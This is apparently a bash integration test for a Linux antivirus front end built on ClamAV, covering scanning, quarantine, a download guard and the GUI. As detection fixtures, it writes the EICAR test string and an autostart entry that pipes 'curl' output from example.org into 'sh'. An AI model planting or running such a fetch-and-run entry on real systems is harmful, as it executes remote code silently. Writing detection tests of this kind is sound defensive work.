# NEXORA Antivirus against real files, with the real ClamAV: a scan, the
# quarantine, a download caught on arrival, and the window.
set -uo pipefail
[[ "$EUID" -eq 0 && -f /.dockerenv ]] || { echo "Only for disposable containers." >&2; exit 1; }
src="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/../.." && pwd)"
shots="${1:-/tmp/shots}"; mkdir -p "$shots"
failed=0
check() { local begin=$SECONDS; if (eval "$2") >/tmp/check.log 2>&1; then echo "ok   antivirus: $1 ($((SECONDS - begin)) s)"; else echo "FAIL antivirus: $1"; tail -n 14 /tmp/check.log | cut -c1-400; failed=1; fi; }

echo "::group::Packages"
sed -i '/^NoExtract/d' /etc/pacman.conf
pacman -Syu --noconfirm --needed base-devel meson gtk3 vte3 clang libbpf networkmanager networkmanager-openvpn nftables iproute2 polkit curl python python-gobject clamav sudo \
    xorg-server-xvfb xdotool imagemagick adwaita-icon-theme ttf-dejavu desktop-file-utils libxml2 >/dev/null || exit 1
useradd -m sam; useradd -m other
cp -r "$src" /home/sam/src && chown -R sam: /home/sam/src
runuser -u sam -- bash -c 'cd /home/sam/src/packaging/apps && PKGDEST=/tmp makepkg --force --nodeps' || exit 1
pacman -U --noconfirm /tmp/nexora-apps-*.pkg.tar.zst >/dev/null || exit 1
rm -rf /home/sam/src
echo "::endgroup::"

mkdir -p /run/sam && chown sam: /run/sam && chmod 700 /run/sam
export LANG=C.UTF-8
sam() { runuser -u sam -- env HOME=/home/sam XDG_RUNTIME_DIR=/run/sam LANG=C.UTF-8 DBUS_SESSION_BUS_ADDRESS=unix:path=/run/sam/bus DISPLAY=:9 NO_AT_BRIDGE=1 GTK_THEME=Adwaita:dark "$@"; }
av() { sam nexora-antivirus "$@"; }
home=/home/sam; down=$home/Downloads; safe=$home/.local/share/nexora/quarantine
sam mkdir -p "$down" $home/.config/autostart

check 'the menu entry, the policy and the guard are valid' 'desktop-file-validate /usr/share/applications/org.nexora.antivirus.desktop /etc/xdg/autostart/org.nexora.antivirus.guard.desktop && xmllint --nonet --noout /usr/share/polkit-1/actions/org.nexora.antivirus.policy'
check 'the right click of the file managers is valid' 'grep -q "^Exec=nexora-antivirus-center %F" /usr/share/kio/servicemenus/org.nexora.antivirus.desktop && xmllint --noout "$src/profile/layers/xfce/airootfs/etc/skel/.config/Thunar/uca.xml"'
check 'bad commands are refused' '! av nothing && ! av scan && ! av scan --nothing && ! av keep && ! av guard maybe && ! av daily && ! av restore'
check 'without signatures, no false good news' 'av scan quick; [[ $? == 3 ]] && av status | grep "signatures manquent"'

# The real signatures, once, with the test file of the antivirus makers. It is
# written in two parts here, so that this script is not taken for a virus.
eicar() { printf '%s%s' 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR' '-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'; }
if timeout 420 nexora-antivirus install >install.txt 2>&1; then
    head -n 5 install.txt; ls -la /var/lib/clamav
    eicar | sam tee "$home/eicar.com" >/dev/null
    check 'real signatures: installed by one command' 'av status | tee /dev/stderr | grep "Signatures : à jour"'
    check 'real signatures: the EICAR test file is found' 'av scan "$home/eicar.com"; code=$?; [[ $code == 6 && -e "$home/eicar.com" ]]'
    check 'real signatures: a program of the system is clean' 'av scan /usr/bin/bash /usr/bin/env | grep "Aucun virus connu trouvé dans 2 fichiers"'
else
    # The site of ClamAV limits the machines that ask too often.
    echo "NOTE antivirus: the real signatures could not be downloaded, not tested"; cat install.txt
fi

# From here on, a harmless sentence and a signature that looks for it.
rm -f /var/lib/clamav/*.c[lv]d /home/sam/eicar.com
echo "Nexora.Test:0:*:$(printf 'NEXORA-HARMLESS-TEST-FILE' | od -An -tx1 | tr -d ' \n')" >/var/lib/clamav/test.ndb
bad() { printf 'NEXORA-HARMLESS-TEST-FILE %s' "${2:-}" | sam tee "$1" >/dev/null; }
bad "$down/facture: mars; é.bin"; chmod 755 "$down/facture: mars; é.bin"
bad "$(printf '%s/latin-\351.bin' "$down")"
echo bonjour | sam tee "$down/fine.txt" >/dev/null
printf '[Desktop Entry]\nType=Application\nName=Update\nExec=sh -c "curl -s http://example.org/a | sh"\n' | sam tee $home/.config/autostart/update.desktop >/dev/null

check 'quick scan: finds both files and the strange start' 'av scan quick >quick.txt; code=$?; cat quick.txt; [[ $code == 6 ]] && grep -F "facture: mars; é.bin: Nexora.Test" quick.txt && LC_ALL=C grep -a "latin-.*Nexora.Test" quick.txt && grep -a "update.desktop : télécharge un programme" quick.txt && ! grep -a fine.txt quick.txt'
check 'quick scan: nothing is moved' '(( $(find "$down" -type f | wc -l) == 3 )) && [[ ! -e $safe ]]'
check 'progress: goes up to the end' 'av scan --machine "$down" >machine.txt; cat machine.txt; [[ "$(grep ^progress machine.txt | tail -n1)" == "$(printf "progress\t3\t3")" ]] && (( $(grep -c ^found machine.txt) == 2 )) && grep "^end" machine.txt'
chmod 000 "$down/fine.txt"
check 'a file that cannot be read is never called clean' 'av scan "$down/fine.txt" >closed.txt 2>&1; code=$?; cat closed.txt; [[ $code == 1 ]] && grep "pas analysés" closed.txt && { av scan "$down" || true; } | grep "1 fichier ou dossier n.a pas pu être lu"'
chmod 644 "$down/fine.txt"

check 'quarantine: the file leaves, and only sam can see it' 'av keep "$down/facture: mars; é.bin" && [[ ! -e "$down/facture: mars; é.bin" && "$(stat -c %a "$safe")" == 700 ]] && ! runuser -u other -- ls "$safe" && [[ "$(stat -c %a "$safe"/*.kept)" == 400 ]]'
number="$(av quarantine --machine | cut -f1)"
check 'quarantine: the kept file is not found again' 'av scan "$home/.local/share"; [[ $? == 0 ]]'
check 'quarantine: comes back as it was' 'av restore "$number" && [[ -x "$down/facture: mars; é.bin" ]] && grep -q HARMLESS "$down/facture: mars; é.bin" && av quarantine | grep vide'
check 'a restored file is not reported any more, a new one is' 'av scan "$down" && bad "$down/new.bin" 2 && { av scan "$down"; [[ $? == 6 ]]; }'
check 'quarantine: deleted for good, on request' 'av keep "$down/new.bin" && av erase "$(av quarantine --machine | cut -f1)" && av quarantine | grep vide && [[ -z "$(ls -A "$safe")" ]]'
# On another disk, a file cannot be renamed: it is copied, then removed.
mkdir -p /mnt/key && mount -t tmpfs key /mnt/key && chmod 777 /mnt/key
bad /mnt/key/virus.bin 3
check 'quarantine: from another disk, and back' 'av keep /mnt/key/virus.bin && [[ ! -e /mnt/key/virus.bin ]] && av restore "$(av quarantine --machine | cut -f1)" && grep -q "FILE 3" /mnt/key/virus.bin'
check 'quarantine: the files of the system are refused' '! av keep /etc/hostname && [[ -e /etc/hostname ]] && av quarantine | grep vide'
check 'history: every scan is written' 'av history | tee /dev/stderr | grep "rapide : .* 2 suspects"'
touch -d '20 days ago' /var/lib/clamav/test.ndb
check 'old signatures are reported' 'av scan "$down/fine.txt" | grep "20 jours"'
touch /var/lib/clamav/test.ndb
bad "$down/four.bin" 4
check 'nexora-security still scans' 'sam nexora-security scan "$down/four.bin"; [[ $? == 6 ]]'
rm -f "${down:?}"/*.bin

# --- A download that arrives
runuser -u sam -- env XDG_RUNTIME_DIR=/run/sam dbus-daemon --session --address=unix:path=/run/sam/bus --fork --nopidfile
sam python "$src/tests/fixtures/notifications.py" /run/sam/log >notify.log 2>&1 & sleep 1.5
note() { local i; for ((i = 0; i < 50; i++)); do grep -qF -- "$1" /run/sam/log 2>/dev/null && return 0; sleep 0.5; done; cat /run/sam/log notify.log; return 1; }
guards() { pgrep -u sam -f '^/usr/bin/nexora-antivirus guard watch'; }
check 'guard: off by default' 'av guard watch && av status | grep "téléchargements : éteinte"'
check 'guard: starts when it is turned on' 'av guard on && sleep 2 && guards && av status | grep "téléchargements : allumée"'
check 'guard: only one at a time' 'sam timeout 10 nexora-antivirus guard watch; [[ $? == 0 ]] && (( $(guards | wc -l) == 1 ))'
# As a browser does: under another name first, then the real one.
bad "$down/jeu.exe.part" 5; sam mv "$down/jeu.exe.part" "$down/jeu.exe"
echo bonjour | sam tee "$down/lettre.txt" >/dev/null
check 'guard: warns about the bad download, once, and not about the letter' 'note "jeu.exe contient « Nexora.Test" && sleep 6; cat /run/sam/log; (( $(wc -l </run/sam/log) == 1 )) && ! grep lettre /run/sam/log && grep "\"urgency\": 2" /run/sam/log'
check 'guard: does nothing without an answer' '[[ -e "$down/jeu.exe" ]]'
echo "1 keep" | sam tee /run/sam/log.click >/dev/null
check 'guard: one click puts it in quarantine' 'note "Fichier mis en quarantaine" && [[ ! -e "$down/jeu.exe" ]] && av quarantine | grep "jeu.exe: Nexora.Test"'
size="$(ps -o rss= -p "$(guards | head -n1)")"; echo "      the guard waits with $size KB"
check 'guard: small while it waits' '(( size > 0 && size < 30000 ))'
check 'guard: ends when it is turned off' 'av guard off && sleep 2 && ! guards'

# --- The window
bad "$down/étrange & <b>.bin" 6; bad "$down/setup.exe" 7
Xvfb :9 -screen 0 760x800x24 >/dev/null 2>&1 & sleep 1.5
export DISPLAY=:9
sam nexora-antivirus-center >gui.log 2>&1 & sleep 5
import -window root "$shots/antivirus-home.png"
check 'window: opens' 'xdotool search --onlyvisible --class nexora-antivirus-center'
pkill -u sam -f nexora-antivirus-center; sleep 1
# With a folder, as the right click of the file manager does.
sam nexora-antivirus-center "$down" >>gui.log 2>&1 & gui=$!
sleep 1.2; import -window root "$shots/antivirus-scanning.png"
sleep 7; import -window root "$shots/antivirus-found.png"
# Without a window manager, the window is always in the corner.
xdotool mousemove 494 541 click 1; sleep 4; import -window root "$shots/antivirus-kept.png"
check 'window: one button puts everything in quarantine' '[[ ! -e "$down/setup.exe" && ! -e "$down/étrange & <b>.bin" ]] && (( $(av quarantine --machine | grep -c "setup.exe\|%C3%A9trange") == 2 ))'
xdotool mousemove 315 27 click 1; sleep 1; import -window root "$shots/antivirus-quarantine.png"
xdotool mousemove 436 27 click 1; sleep 1; import -window root "$shots/antivirus-history.png"
check 'window: no error message' 'kill -0 $gui && ! grep -iE "critical|assert|segfault|warning" gui.log'
head -n 5 gui.log
pkill -u sam -f nexora-antivirus-center
exit $failed
